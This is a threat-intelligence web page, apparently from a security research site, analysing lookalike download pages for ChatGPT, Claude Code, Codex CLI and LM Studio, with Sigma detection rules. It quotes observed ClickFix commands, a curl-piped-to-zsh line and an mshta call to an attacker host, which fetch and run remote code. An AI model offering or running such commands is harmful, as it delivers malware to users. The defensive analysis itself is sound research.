---
layout: default
title: "Software Impersonation Infrastructure: Trend Analysis"
description: "Confirmed masquerading delivery infrastructure - favicon-pivot hunts, JS-gated EXE campaigns, ClickFix install modals, and developer-tool domain squats mapped through the Detection Chokepoint Framework."
permalink: /trends/masq-infra/
---

<style>
/* ── Page layout (matches ClickGrab / Edge Exploits) ───────────────────── */
.mi-page h1 { font-size: 1.6rem; font-weight: 700; margin-bottom: .25rem; } /* color: theme-arcade.css accent */
.mi-page h2 { font-size: 1.15rem; font-weight: 700; color: var(--text); margin: 2.5rem 0 .75rem; border-bottom: 1px solid transparent; border-image: linear-gradient(to right, var(--accent), var(--border) 35%, transparent) 1; padding-bottom: .4rem; }
.mi-page h3 { font-size: 1rem; font-weight: 600; color: var(--text); margin: 1.5rem 0 .5rem; }
.mi-page p, .mi-page li { color: var(--text-muted); font-size: .9rem; line-height: 1.7; }
.mi-page a { color: var(--link); }
.mi-meta { color: var(--text-muted); font-size: .8rem; margin-bottom: 1.75rem; }

.mi-stats { display: flex; gap: 1rem; flex-wrap: wrap; margin: 1.25rem 0 2rem; }
.mi-stat { flex: 1 1 140px; background: var(--bg-card); border: 1px solid var(--border); border-radius: 8px; padding: .85rem 1rem; box-shadow: 0 4px 16px rgba(0,0,0,0.25), inset 0 1px 0 rgba(255,255,255,0.04); }
.mi-stat-val { font-size: 1.85rem; font-weight: 700; color: var(--text); font-family: var(--font-mono); line-height: 1.2; }
.mi-stat-lbl { font-size: .72rem; color: var(--text-muted); margin-top: .2rem; text-transform: uppercase; letter-spacing: .04em; }

.mi-chain { display: flex; align-items: flex-start; gap: 0; flex-wrap: wrap; margin: 1.5rem 0 2rem; }
.mi-chain-stage { flex: 1 1 90px; min-width: 80px; border: 1px solid var(--border); border-radius: 6px; padding: .6rem .5rem; text-align: center; background: var(--bg-card); position: relative; }
.mi-chain-stage + .mi-chain-stage { margin-left: -1px; border-radius: 0; }
.mi-chain-stage:first-child { border-radius: 6px 0 0 6px; }
.mi-chain-stage:last-child { border-radius: 0 6px 6px 0; }
.mi-chain-stage--blind { border-top: 3px solid var(--border); }
.mi-chain-stage--t1 { border-top: 3px solid var(--high); box-shadow: inset 0 3px 10px -5px rgba(227,179,65,0.4); }
.mi-chain-stage--t2 { border-top: 3px solid var(--accent); box-shadow: inset 0 3px 10px -5px rgba(240,136,62,0.4); }
.mi-chain-stage--t3 { border-top: 3px solid var(--critical); box-shadow: inset 0 3px 10px -5px rgba(218,54,51,0.4); }
.mi-chain-label { font-size: .72rem; font-weight: 600; color: var(--text); line-height: 1.3; display: block; }
.mi-chain-sub { font-size: .62rem; color: var(--text-muted); margin-top: .25rem; display: block; }
.mi-tier-badge { display: inline-block; font-size: .6rem; font-weight: 700; padding: .1rem .35rem; border-radius: 3px; margin-top: .35rem; letter-spacing: .03em; }
.mi-tier-blind { background: var(--bg-input); color: var(--text-muted); }
.mi-tier-t1 { background: rgba(227,179,65,.15); color: var(--high); }
.mi-tier-t2 { background: rgba(240,136,62,.15); color: var(--accent); }
.mi-tier-t3 { background: rgba(218,54,51,.15); color: var(--critical); }
.mi-chain-arrow { align-self: center; flex: 0 0 auto; color: var(--border); font-size: 1.2rem; padding: 0 .1rem; margin-top: -2px; }

.mi-callout { border-radius: 6px; padding: .85rem 1rem; margin: .75rem 0; font-size: .875rem; border-left: 3px solid; }
.mi-callout--warn { background: rgba(227,179,65,.08); border-color: var(--high); color: var(--text); box-shadow: inset 3px 0 12px -5px rgba(227,179,65,0.35); }
.mi-callout--alert { background: rgba(218,54,51,.08); border-color: var(--critical); color: var(--text); box-shadow: inset 3px 0 12px -5px rgba(218,54,51,0.35); }
.mi-callout--info { background: rgba(56,139,253,.08); border-color: var(--low); color: var(--text); box-shadow: inset 3px 0 12px -5px rgba(56,139,253,0.35); }
.mi-callout--tip { background: rgba(63,185,80,.08); border-color: var(--medium); color: var(--text); box-shadow: inset 3px 0 12px -5px rgba(63,185,80,0.35); }
.mi-callout strong { color: var(--text); }

.mi-table { width: 100%; border-collapse: collapse; font-size: .85rem; margin: .75rem 0 1.5rem; }
.mi-table th { text-align: left; color: var(--text-muted); font-size: .72rem; text-transform: uppercase; letter-spacing: .04em; border-bottom: 1px solid var(--border); padding: .4rem .6rem; font-weight: 600; }
.mi-table td { padding: .45rem .6rem; border-bottom: 1px solid var(--border); color: var(--text); font-size: .82rem; vertical-align: top; }
.mi-table tr:hover td { background: rgba(255,255,255,0.02); }
.mi-table .mono { font-family: var(--font-mono); }
.mi-table .muted { color: var(--text-muted); }

.mi-methodology { background: var(--bg-card); border: 1px solid var(--border); border-left: 3px solid var(--accent); border-radius: 6px; padding: .75rem 1rem; margin: 1rem 0 1.5rem; font-size: .82rem; color: var(--text-muted); }

.mi-class-stealer, .mi-class-c2, .mi-class-rmm, .mi-class-loader, .mi-class-unknown {
  font-size: .72rem; font-weight: 600; padding: .15rem .5rem; border-radius: 3px;
  font-family: var(--font-mono); text-transform: uppercase; letter-spacing: .04em; white-space: nowrap;
}
.mi-class-stealer { background: #ef444420; color: #ef4444; border: 1px solid #ef444440; }
.mi-class-c2 { background: #f9731620; color: #f97316; border: 1px solid #f9731640; }
.mi-class-rmm { background: #8b5cf620; color: #8b5cf6; border: 1px solid #8b5cf640; }
.mi-class-loader { background: #06b6d420; color: #06b6d4; border: 1px solid #06b6d440; }
.mi-class-unknown { background: #6b728020; color: #6b7280; border: 1px solid #6b728040; }

.mi-campaign-card { background: var(--bg-card); border: 1px solid var(--border); border-radius: 8px; padding: 1rem 1.25rem; margin-bottom: 1rem; }
.mi-campaign-title { font-weight: 700; color: var(--text); font-size: .95rem; margin-bottom: .35rem; }
.mi-campaign-meta { display: flex; gap: .75rem; flex-wrap: wrap; font-size: .78rem; color: var(--text-muted); margin-bottom: .5rem; }
.mi-tag { display: inline-block; font-size: .65rem; font-weight: 700; padding: .15rem .4rem; border-radius: 3px; letter-spacing: .03em; margin-right: .25rem; }
.mi-tag-live { background: rgba(63,185,80,.15); color: #3fb950; }
.mi-tag-survey { background: rgba(107,114,128,.15); color: var(--text-muted); }

.mi-bar-wrap { display: flex; align-items: center; gap: .75rem; margin: .35rem 0; }
.mi-bar { height: 18px; border-radius: 3px; min-width: 4px; background: var(--accent); opacity: .65; }
.mi-bar-label { font-size: .78rem; color: var(--text-muted); min-width: 160px; }
.mi-bar-count { font-size: .78rem; color: var(--text-muted); font-family: var(--font-mono); }

.mi-chain-notice { background: var(--bg-card); border: 1px solid var(--border); border-left: 3px solid #6b7280; border-radius: 6px; padding: .75rem 1rem; font-size: .82rem; color: var(--text-muted); margin: .75rem 0; }

.logic-block { background: var(--bg-code); border: 1px solid var(--border); border-radius: 6px; font-family: var(--font-mono); font-size: .78rem; line-height: 1.6; }

.det-rec { background: var(--bg-card); border: 1px solid var(--border); border-radius: 6px; margin: 1rem 0; overflow: hidden; }
.det-rec-header { display: flex; align-items: flex-start; gap: 0.8rem; padding: 1rem 1.2rem; }
.det-rec-tier { font-family: var(--font-mono); font-size: 0.65rem; font-weight: 700; letter-spacing: 0.08em; padding: 3px 10px; border-radius: 3px; white-space: nowrap; margin-top: 2px; flex-shrink: 0; }
.det-rec-title { font-weight: 600; color: var(--text); font-size: 0.92rem; line-height: 1.4; }
.det-rec-desc { color: var(--text-muted); font-size: 0.85rem; margin-top: 0.3rem; line-height: 1.5; }
.det-rec details { padding: 0 1.2rem; margin: 0; }
.det-rec details[open] { padding-bottom: 1rem; }
.det-rec summary { font-family: var(--font-mono); font-size: 0.75rem; color: var(--text-muted); cursor: pointer; margin: 0; padding: 0.5rem 0; list-style: none; display: flex; align-items: center; gap: 0.4rem; }
.det-rec summary::-webkit-details-marker { display: none; }
.det-rec summary::before { content: "›"; color: var(--text-dim); transition: transform .15s; }
details[open] > summary::before { transform: rotate(90deg); }
details[open] > summary { margin-bottom: 0.4rem; }
.tier-1 { background: rgba(218,54,51,0.15); color: var(--critical); }
.tier-2 { background: rgba(240,136,62,0.15); color: var(--accent); }
.tier-na { background: rgba(107,114,128,0.15); color: var(--text-muted); }
.mi-payload-example { background: var(--bg-code); border: 1px solid var(--border); border-radius: 6px; padding: .75rem 1rem; margin: .5rem 0; overflow-x: auto; font-size: .78rem; }
</style>

{% include trend-study-assets.html navigation=true %}
<noscript><style>.editorial-study :is(.study-series,.study-chart-hint) { display:none; }</style></noscript>
{% assign hunts = site.data.masq_infra_hunts.meta %}
<div class="study-layout editorial-study study-reading-layout">
  <header class="study-opening" id="overview">
    <p class="study-breadcrumb"><a href="{{ '/trends/' | relative_url }}">Trends</a> / Infrastructure and incident research</p>
    <h1 id="research-brief-title">Software impersonation infrastructure</h1>
    <p class="study-deck" id="research-brief" data-research-question="findings">Lookalike software pages can lead to a download, a clipboard instruction or a credential form. Armorsteal staged an unauthorized component alongside a genuine Chocolatey install.</p>
    <p class="study-prose">{{ hunts.hunt_count }} reviewed infrastructure hunts · {{ hunts.date_range }}. Weekly snapshots, pipeline totals and reported cases have separate populations.</p>
      <p class="study-decision"><strong>For defenders</strong> Verify the download’s origin and follow the resulting activity on the endpoint or in identity logs.</p>
  </header>
  {% include trend-study-navigation.html entries="distribution|Distribution and lures;reported-cases|Reported cases;framework|Software and identity boundaries;detections|Defensive strategy;research-evidence|Evidence and sources" %}
  <article class="mi-page study-article" aria-label="Software impersonation research">
    <section class="study-chapter" id="distribution" aria-labelledby="masq-distribution">
      <h2 id="masq-distribution" data-trend-question="change">What is changing?</h2>
      <p class="study-lead" data-research-question="delivery">The archived hunts describe different uses of lookalike software pages, including installer delivery, submitted instructions and lookalikes with limited delivery evidence. Two of the {{ hunts.hunt_count }} reviewed hunts recorded confirmed delivery artifacts. The reviewed hunt set does not measure a shift in frequency.</p>
      <details class="study-disclosure study-collection">
        <summary>Sources and collection scope</summary>
        <dl class="study-scope">
          <div><dt>Infrastructure hunts</dt><dd>{{ hunts.hunt_count }} reviewed hunts · {{ hunts.date_range }}</dd></div>
          <div><dt>Incident reporting</dt><dd>ThreatLabz’s Armorsteal analysis, September and early October 2026. Huntress’s counterfeit VPN investigation has a separate scope.</dd></div>
          <div><dt>Historical records</dt><dd>Weekly domain snapshots and an independent IOC pipeline aggregate.</dd></div>
        </dl>
      </details>
      <h3 data-trend-question="consistency">What remains behaviorally consistent?</h3>
      <p class="study-prose">The lookalikes present a trusted software identity. A page title, favicon and screenshot may all come from the same response and share one evidence origin. Use the observed installer, browser handoff or form receiver to choose the next source. Operator identity requires its own evidence.</p>
{% if site.data.masq_infra_hunts.infra_patterns.size > 0 %}
<h3>Infrastructure Patterns Across Hunts</h3>
{% assign max_pat = site.data.masq_infra_hunts.infra_patterns.first.hunt_count | default: 1 %}
{% for pat in site.data.masq_infra_hunts.infra_patterns %}
{% assign bar_w = pat.hunt_count | times: 100.0 | divided_by: max_pat %}
<div class="mi-bar-wrap">
  <span class="mi-bar-label">{{ pat.pattern }}</span>
  <div aria-hidden="true"><div class="mi-bar" style="width:{{ bar_w }}%"></div></div>
  <span class="mi-bar-count">{{ pat.hunt_count }}/{{ site.data.masq_infra_hunts.meta.hunt_count }}</span>
</div>
{% endfor %}
{% endif %}

<details class="study-disclosure" data-preview-omit="archive">
  <summary>Hunt notes, brand evidence and operator comparison</summary>
  <div class="study-disclosure-body">
<h2 id="campaigns">Archived hunt and brand findings</h2>
<p>Validated hunts from the de-intel-pipeline. Each object passed schema, citation, and source-diversity validation before promotion to <code>hunts/</code>.</p>

{% if site.data.masq_infra_hunts.campaigns.size > 0 %}
{% for camp in site.data.masq_infra_hunts.campaigns %}
<div class="mi-campaign-card">
  <div class="mi-campaign-title">{{ camp.brand }}</div>
  <div class="mi-campaign-meta">
    <span>{{ camp.date_start }} → {{ camp.date_end }}</span>
    <span>{{ camp.ioc_count }} IOCs</span>
    <span>{{ camp.ttp_count }} TTPs</span>
    {% if camp.confirmed_delivery %}
    <span class="mi-tag mi-tag-live">CONFIRMED DELIVERY</span>
    {% else %}
    <span class="mi-tag mi-tag-survey">SURVEY / SQUAT</span>
    {% endif %}
  </div>
  <p style="margin:0;font-size:.85rem;color:var(--text-muted)">
    <strong style="color:var(--text)">{{ camp.threat_name }}</strong> -
    {% for method in camp.delivery_methods %}{{ method }}{% unless forloop.last %}, {% endunless %}{% endfor %}
  </p>
  {% if camp.domains.size > 0 %}
  <p style="margin:.5rem 0 0;font-size:.78rem;font-family: var(--font-mono);color:var(--text-muted)">
    {% for d in camp.domains limit:4 %}<code>{{ d }}</code>{% unless forloop.last %} · {% endunless %}{% endfor %}
  </p>
  {% endif %}
</div>
{% endfor %}

{% if site.data.masq_infra_hunts.brand_matrix.size > 0 %}
<h3>Brand Impersonation Matrix</h3>
<div class="trend-table-scroll" tabindex="0" role="region" aria-label="Study data table">
<table class="mi-table">
  <thead><tr><th>Brand</th><th>Campaigns</th><th>Delivery methods</th><th>Confirmed delivery</th></tr></thead>
  <tbody>
    {% for row in site.data.masq_infra_hunts.brand_matrix %}
    <tr>
      <td><strong>{{ row.brand }}</strong></td>
      <td class="muted">{{ row.campaign_count }}</td>
      <td class="muted">{% for m in row.delivery_methods %}{{ m }}{% unless forloop.last %}; {% endunless %}{% endfor %}</td>
      <td>{% if row.confirmed_delivery %}<span class="mi-confirmed">Yes</span>{% else %}<span class="muted">No</span>{% endif %}</td>
    </tr>
    {% endfor %}
  </tbody>
</table>
</div>
{% endif %}
{% else %}
<div class="mi-chain-notice">No hunt data loaded. Run <code>python scripts/transform_intel_hunts.py</code> to generate <code>_data/masq_infra_hunts.yml</code>.</div>
{% endif %}

<!-- ── ChatGPT / MROScanner ──────────────────────────────────────────── -->
<h2 id="chatgpt">ChatGPT Impersonation - MROScanner OU Installer</h2>
<p>A fake "ChatGPT for Windows" download page (<code>chatgpt-windows.com</code>) on Oracle Cloud serves a 2.3 MB Inno Setup installer signed by Estonian shell company <code>MROScanner OU</code>. Download is JS-gated - no static link in HTML - with Windows-only UA fingerprinting and per-visitor affiliate tracking via a PHP backend. Payload staged on BunnyCDN.</p>

<pre class="logic-block rounded-lg p-4 overflow-x-auto text-[.8rem]"><code>POST /init/tracking.php
→ returns per-visitor URL: https://app-cg.b-cdn.net/ChatGPT_Installer.exe?hash=&lt;token&gt;

ChatGPT_Installer.exe
SHA-256: 17dc646d645252196a19e87752fa21dbe7b626cd71a9dacddebd9a2ed8f1e16e
Signer: MROScanner OU (SSL.com, thumbprint E3B6CF11...)</code></pre>

<div class="mi-callout mi-callout--alert">
  <strong>The cert is the stickiest signal.</strong> MROScanner OU + thumbprint <code>E3B6CF11...</code> appears on the analyzed signed binaries (validity through April 2027). The observed domains and CDN buckets rotated. The certificate is an investigation pivot for the samples that share it. Monitor VT/Hunt.io for new hits on this signer.
</div>

<div class="mi-callout mi-callout--warn">
  <strong>JS-only download gate defeats static scanners.</strong> URLScan sees a blank download page. The payload URL surfaces only after JavaScript executes a POST to <code>/init/tracking.php</code>. Non-Windows user-agents get "Unsupported System" - further reducing scanner noise and narrowing the victim pool to paid malvertising traffic (UTM params: <code>fbclid</code>, <code>bid</code>, <code>tid</code>).
</div>

<div class="trend-table-scroll" tabindex="0" role="region" aria-label="Study data table">
<table class="mi-table">
  <thead><tr><th>Signal</th><th>Durability</th><th>Notes</th></tr></thead>
  <tbody>
    <tr><td class="mono">chatgpt-windows.com</td><td>Medium</td><td class="muted">3-year squatter history; repurposed May 2026</td></tr>
    <tr><td class="mono">app-cg.b-cdn.net</td><td>Low</td><td class="muted">CDN bucket - hash the binary when sandbox completes</td></tr>
    <tr><td class="mono">MROScanner OU cert</td><td>High</td><td class="muted">Pivot on thumbprint across VT/Hunt.io</td></tr>
    <tr><td class="mono">/init/tracking.php</td><td>Medium</td><td class="muted">Same PHP structure links sibling campaigns</td></tr>
  </tbody>
</table>
</div>

<!-- ── Claude Code ClickFix ──────────────────────────────────────────── -->
<h2 id="claude">Claude Code - ClickFix Install Modal</h2>
<p>Three fake "Download Claude" pages clone claude.com and present a fake install modal. Mac victims run a base64-concealed <code>curl | zsh</code> command; Windows victims run <code>mshta https://download.version-516.com/claude</code>. The kit predates Claude targeting - <code>/other</code> path was active 12 days before <code>/claude</code>.</p>

<pre class="logic-block rounded-lg p-4 overflow-x-auto text-[.8rem]"><code># Mac - social cover echo, then malicious curl
echo "Downloading Claude: https://claude.ai/install.sh" && curl -s $(echo '&lt;base64&gt;' | openssl base64 -d -A) | zsh

# Windows - HTA via signed LOLBin
mshta https://download.version-516.com/claude</code></pre>

<div class="mi-callout mi-callout--alert">
  <strong>Different delivery model - no file on disk for the primary vector.</strong> Paste-to-run bypasses SmartScreen entirely. The victim opens a terminal, reads a command that looks like official Anthropic install docs, and executes it. Cross-platform delivery (Mac + Windows) from the same kit with per-site payload domain rotation (<code>xprssit.com</code> vs <code>ewabeniak.com</code>).
</div>

<div class="mi-callout mi-callout--info">
  <strong>Real Anthropic analytics appeared in the reviewed clone pages.</strong> The pages loaded Segment, Amplitude, and <code>claude-custom-tracking.js</code> from <code>www.anthropic.com</code>. Victim traffic blends into legitimate claude.com analytics noise - a subtle signal worth monitoring if you correlate page views with actual installs.
</div>

<div class="trend-table-scroll" tabindex="0" role="region" aria-label="Study data table">
<table class="mi-table">
  <thead><tr><th>Domain</th><th>Role</th></tr></thead>
  <tbody>
    <tr><td class="mono">uneifoifow-3ndfskq.pages.dev</td><td class="muted">Cloudflare Pages lure; Mac payload via xprssit.com</td></tr>
    <tr><td class="mono">too.clawddddd.com</td><td class="muted">Typosquat lure; Mac payload via ewabeniak.com</td></tr>
    <tr><td class="mono">download.version-516.com</td><td class="muted">Shared Windows HTA host (/claude, /other)</td></tr>
    <tr><td class="mono">xprssit.com / ewabeniak.com</td><td class="muted">Per-site Mac shell script delivery (/curl/&lt;hash&gt;)</td></tr>
  </tbody>
</table>
</div>

<!-- ── Codex CLI ─────────────────────────────────────────────────────── -->
<h2 id="codex">OpenAI Codex CLI - Domain Squatting</h2>
<p>The archived 2026 hunt found domains using the Codex CLI product name. One page exposed a sign-in route. The hunt did not establish credential submission, search-result manipulation, or binary delivery.</p>

<div class="mi-callout mi-callout--warn">
  <strong>Verify which distribution channel a developer reached.</strong> A matching product name or page title is useful context. A separate Claude Code hunt observed paste-to-run pages. The Codex domain survey leaves that delivery route unconfirmed for its own cases.
</div>

<div class="trend-table-scroll" tabindex="0" role="region" aria-label="Study data table">
<table class="mi-table">
  <thead><tr><th>Domain</th><th>Status</th><th>Pattern</th></tr></thead>
  <tbody>
    <tr><td class="mono">codex-cli.org</td><td class="muted">Phishing-tagged; dormant empty HTML</td><td>Squats npm package name</td></tr>
    <tr><td class="mono">codexhub.click</td><td class="muted">Vietnamese Codex CLI page + /login</td><td>Credential harvest suspected</td></tr>
    <tr><td class="mono">codexcli.homes</td><td class="muted">TLS cipher mismatch at scan time</td><td>Conditional serving unverified</td></tr>
    <tr><td class="mono">codexcli.gr.com</td><td class="muted">404 at scan time</td><td>Dormant squat infrastructure</td></tr>
  </tbody>
</table>
</div>

<!-- ── LM Studio ───────────────────────────────────────────────────────── -->
<h2 id="lmstudio">LM Studio - API Endpoint Impersonation</h2>
<p><code>lmstudio.co.com</code> redirects to <code>www.api.lmstudio.co.com</code>, impersonating the LM Studio local API server (normally <code>localhost:1234</code>). The survey did not establish installer delivery. A client configured to use an untrusted endpoint could expose application data. The survey does not establish a disclosure.</p>

<div class="mi-callout mi-callout--tip">
  <strong>The supply chain of developer tooling config.</strong> A domain at <code>api.lmstudio.co.com</code> is indistinguishable from a legitimate remote LM Studio endpoint in a config string. Watch for this pattern on Ollama (<code>localhost:11434</code>), Jan.ai, AnythingLLM. DNS was pulled by May 11, 2026 after community phishing reports.
</div>

<!-- ── Notion (brief) ──────────────────────────────────────────────────── -->
<h3 id="notion">Notion Coverage Survey</h3>
<p>Favicon pivot for Notion returned 5,692 non-Notion hits - structurally too noisy because Notion is used as a CMS backend by thousands of legitimate sites. No active Windows/Mac delivery campaign detected in the last 90 days. Only finding: <code>notiondownload.com</code> (Android APK squatter, Hostinger).</p>

<div class="mi-callout mi-callout--info">
  <strong>Not every brand is pivot-able.</strong> Heavily embedded brands (Notion, Google Docs) copy favicons verbatim across legitimate third-party sites. File-type narrowing (<code>filename:*.exe</code>) requires a URLScan API key. Title pivots and domain-pattern queries are the fallback when favicon hash pivots produce unusable noise.
</div>

<!-- ── Operator comparison ─────────────────────────────────────────────── -->
<h2 id="operators">Cross-Campaign Operator Comparison</h2>
<p>Two distinct delivery philosophies emerged from the May 2026 hunt window - traditional EXE distribution vs. paste-to-run developer targeting.</p>

<div class="trend-table-scroll" tabindex="0" role="region" aria-label="Study data table">
<table class="mi-table">
  <thead>
    <tr><th></th><th>MROScanner OU (ChatGPT)</th><th>ClickFix Install Modal (Claude)</th></tr>
  </thead>
  <tbody>
    <tr><td><strong>Delivery</strong></td><td class="muted">EXE download (JS-gated)</td><td class="muted">Paste-to-run command</td></tr>
    <tr><td><strong>File on disk</strong></td><td class="muted">Yes - Inno Setup installer</td><td class="muted">No file for primary vector</td></tr>
    <tr><td><strong>Code signing</strong></td><td class="muted">Shell-company Authenticode</td><td class="muted">Not applicable</td></tr>
    <tr><td><strong>OS targeting</strong></td><td class="muted">Windows only (UA filter)</td><td class="muted">Mac + Windows (separate commands)</td></tr>
    <tr><td><strong>Obfuscation</strong></td><td class="muted">BunnyCDN + per-visitor hash</td><td class="muted">Base64 URL in JS + domain rotation</td></tr>
    <tr><td><strong>Infrastructure</strong></td><td class="muted">Oracle Cloud dedicated VM</td><td class="muted">Cloudflare Pages (ephemeral)</td></tr>
    <tr><td><strong>Traffic model</strong></td><td class="muted">Paid malvertising (UTM tracking)</td><td class="muted">Real brand analytics loaded</td></tr>
    <tr><td><strong>Kit reuse</strong></td><td class="muted">Unknown</td><td class="muted">Confirmed multi-brand (/other path)</td></tr>
    <tr><td><strong>Sophistication</strong></td><td class="muted">Medium</td><td class="muted">Medium-high</td></tr>
  </tbody>
</table>
</div>

<div class="mi-callout mi-callout--warn">
  <strong>Two delivery patterns targeting developer-tool users.</strong> One hunt documented a signed installer and traffic-tracking parameters. The other documented clipboard instructions. Those observations support separate endpoint investigations. They leave the number of operators, attribution and paid traffic arrangements unresolved.
</div>

{% if site.data.masq_infra_hunts.ttp_summary.size > 0 %}
<h3>MITRE Technique Frequency (Hunts)</h3>
<div class="trend-table-scroll" tabindex="0" role="region" aria-label="Study data table">
<table class="mi-table">
  <thead><tr><th>Technique</th><th>Label</th><th>Hunts</th></tr></thead>
  <tbody>
    {% for ttp in site.data.masq_infra_hunts.ttp_summary %}
    <tr>
      <td class="mono">{{ ttp.mitre_id }}</td>
      <td class="muted">{{ ttp.label }}</td>
      <td>{{ ttp.count }}</td>
    </tr>
    {% endfor %}
  </tbody>
</table>
</div>
{% endif %}
  </div>
</details>

    </section>
    <section class="study-chapter" id="reported-cases" aria-labelledby="masq-cases">
      <h2 id="masq-cases" data-trend-question="procedures">Which downstream procedures are documented?</h2>
      <p class="study-lead" data-research-question="downstream">ThreatLabz linked Chocolatey and Microsoft Activation Scripts lookalikes to Armorsteal. In the analyzed Chocolatey path, the genuine installer ran while a separate unauthorized component was staged. This finding applies to the reviewed sample. <a href="https://www.zscaler.com/blogs/security-research/seo-poisoning-campaign-delivers-new-armorsteal-malware">ThreatLabz’s sample analysis</a></p>
      <h3 id="package-lineage-and-identity">Package lineage and identity continuity</h3>
      <p class="study-prose">In a separate intrusion, eSentire reported that a Microsoft-signed bootstrap offered as a snipping tool installed a different Store package, Setup Assistant. Compare the requested product, the retrieved bootstrap and the package recorded by the deployment service on that endpoint. <a href="https://www.esentire.com/blog/vinci-rat-lives-in-the-microsoft-store">eSentire’s package investigation</a></p>
      <p class="study-prose">In a separate impersonated Teams booking case, Huntress reported a successful Microsoft Authentication Broker sign-in and later activity under the same identity session ID. Qualify the tenant, account, client and session in provider-native records. Verify any claimed downstream change at the workload. These two comparisons leave the Armorsteal and WatchGuard case-specific evidence gaps open. <a href="https://www.huntress.com/blog/crafty-microsoft-teams-booking-flow-disguises-device-code-phishing">Huntress’s Teams booking investigation</a></p>
      <details class="study-disclosure">
        <summary>Investigate downstream evidence and relationships</summary>
        <div class="study-disclosure-body">
          {% include trend-evidence-relationships.html study="masq" %}
      {% include trend-investigation.html study="masq" part="workbench" compact=true %}
        </div>
      </details>
      <h3>A separate route through a credential form</h3>
      <p class="study-prose">In October 2026, Huntress documented a WatchGuard VPN lookalike whose page offered a legitimate installer and used a separate credential collector. The investigation established the visit and page behavior. The investigated user’s submission remained unconfirmed. <a href="https://www.huntress.com/blog/fake-watchguard-vpn-credential-phishing">Huntress’s investigation</a></p>
    </section>
    <section class="study-chapter trend-route-framework" aria-labelledby="framework">
<h2 id="framework" data-trend-question="boundaries">Which native boundaries remain relevant?</h2>
<p class="study-lead" data-research-question="boundaries">Software impersonation brings visitors to a page or artifact presented as a trusted product. The documented installer routes reach the endpoint when the operating system starts the installer or evaluates submitted input. A lookalike sign-in form follows a different route: the browser submits data to a receiver, and any later account use requires separate identity evidence. The cards show observations across these routes.</p>

<div class="mi-chain" role="list" aria-label="Software impersonation observation points">
  <div class="mi-chain-stage mi-chain-stage--blind" role="listitem">
    <span class="mi-chain-label">Brand context</span>
    <span class="mi-chain-sub">Favicon and title pivots</span>
    <span class="mi-tier-badge mi-tier-blind">CONTEXT</span>
  </div>
  <div class="mi-chain-stage mi-chain-stage--blind" role="listitem">
    <span class="mi-chain-label">Domain registration</span>
    <span class="mi-chain-sub">New domains in some cases</span>
    <span class="mi-tier-badge mi-tier-blind">T1583.001 DOMAINS</span>
  </div>
  <div class="mi-chain-stage mi-chain-stage--blind" role="listitem">
    <span class="mi-chain-label">Lure page build</span>
    <span class="mi-chain-sub">Impersonated branding</span>
    <span class="mi-tier-badge mi-tier-blind">T1036.005 MASQ</span>
  </div>
  <div class="mi-chain-stage mi-chain-stage--t1" role="listitem">
    <span class="mi-chain-label">Payload staging</span>
    <span class="mi-chain-sub">Separate hosting in some cases</span>
    <span class="mi-tier-badge mi-tier-t1">T1608.001 STAGE</span>
  </div>
  <div class="mi-chain-stage mi-chain-stage--t1" role="listitem">
    <span class="mi-chain-label">Delivery gate</span>
    <span class="mi-chain-sub">JS click, UA filter, modal</span>
    <span class="mi-tier-badge mi-tier-t1">WEB TELEMETRY</span>
  </div>
  <div class="mi-chain-stage mi-chain-stage--t3" role="listitem">
    <span class="mi-chain-label">User execution</span>
    <span class="mi-chain-sub">Endpoint execution route</span>
    <span class="mi-tier-badge mi-tier-t3">T1204.002 EXEC</span>
  </div>
</div>

<div class="mi-callout mi-callout--info">
  <strong>Join delivery context to the affected resource.</strong> Domain registration, copied branding and favicon matches help scope exposure. Some cases use existing hosting, a delivery gate or a staged payload. Use DNS and proxy records to investigate those branches, then look for attributed process or file activity on the installer route and form or identity records on the credential route. A signed installer or lookalike visit alone leaves secondary execution and credential disclosure unresolved.
</div>

    </section>
    <section class="study-chapter" id="detections" aria-labelledby="masq-strategy">
      <h2 id="masq-strategy" data-trend-question="decision">What should a constrained defender do differently?</h2>
      <ul class="study-prose" data-research-question="telemetry">
        <li><strong>Trace the download or install.</strong> Join browser and download provenance to process starts, command lines and files written around the install. Check which process produced each secondary artifact.</li>
        <li><strong>Scope credential exposure.</strong> Look for form submission or egress associated with the page. Investigate any later sign-in separately with identity records.</li>
      </ul>
      <p class="study-prose" data-research-question="actions">Verify the distribution channel first. If an installer ran, prioritize the host's process and file evidence. If the only observation is a lookalike visit, review the browser and identity records before concluding that an account was used.</p>
      {% include trend-investigation.html study="masq" part="artifacts" guidance="detections" %}
<details class="study-disclosure" data-preview-omit="archive">
  <summary>Technical detection guidance and published examples</summary>
  <div class="study-disclosure-body">
<h3>Candidate selectors and technical examples</h3>
<p>The recommendations identify candidate observations along the reported routes. Endpoint selectors can carry across brand names when the observed behavior remains the same. Domain-specific matches help scope a known campaign. Validate both against local telemetry and benign activity.</p>

<div class="det-rec">
  <div class="det-rec-header">
    <span class="det-rec-tier tier-1">T1036.005</span>
    <div>
      <div class="det-rec-title">PE OriginalFilename mismatch</div>
      <div class="det-rec-desc">Alert when a process OriginalFilename from the PE version resource does not match its running filename. Adversaries rename malicious binaries - they rarely recompile with matching resources.</div>
    </div>
  </div>
  <details>
    <summary>Example detection logic</summary>
<pre class="mi-payload-example"><code>title: Masqueraded Installer OriginalFilename Mismatch
logsource:
  category: process_creation
  product: windows
detection:
  selection:
    Image|endswith:
      - '\ChatGPT_Installer.exe'
      - '\ZoomInstaller.exe'
      - '\DiscordSetup.exe'
    CurrentDirectory|contains:
      - '\Downloads\'
      - '\AppData\Local\Temp\'
  filter_legit:
    OriginalFileName|contains:
      - 'ChatGPT'
      - 'Zoom'
      - 'Discord'
  condition: selection and not filter_legit
level: high</code></pre>
  </details>
</div>

<div class="det-rec">
  <div class="det-rec-header">
    <span class="det-rec-tier tier-1">T1553.002</span>
    <div>
      <div class="det-rec-title">Shell-company signed binary from user download path</div>
      <div class="det-rec-desc">A signed binary executing from Downloads after a browser spawn is more anomalous than unsigned execution in managed environments. Legitimate signed software deploys via IT tooling, not user download directories. MROScanner OU is a known shell-company signer pattern.</div>
    </div>
  </div>
  <details>
    <summary>Observed signers (1)</summary>
<pre class="mi-payload-example"><code>ChatGPT_Installer.exe
Signer: MROScanner OU (Tallinn, EE)
CA: SSL.com Code Signing Intermediate CA RSA R1
Thumbprint: E3B6CF111525417CE68C1CBE99E257DBAC54D071
Valid: 2026-04-22 to 2027-04-21</code></pre>
  </details>
  <details>
    <summary>Example detection logic</summary>
<pre class="mi-payload-example"><code>title: Signed Installer Executed From Downloads After Browser Spawn
logsource:
  category: process_creation
  product: windows
detection:
  selection_parent:
    ParentImage|endswith:
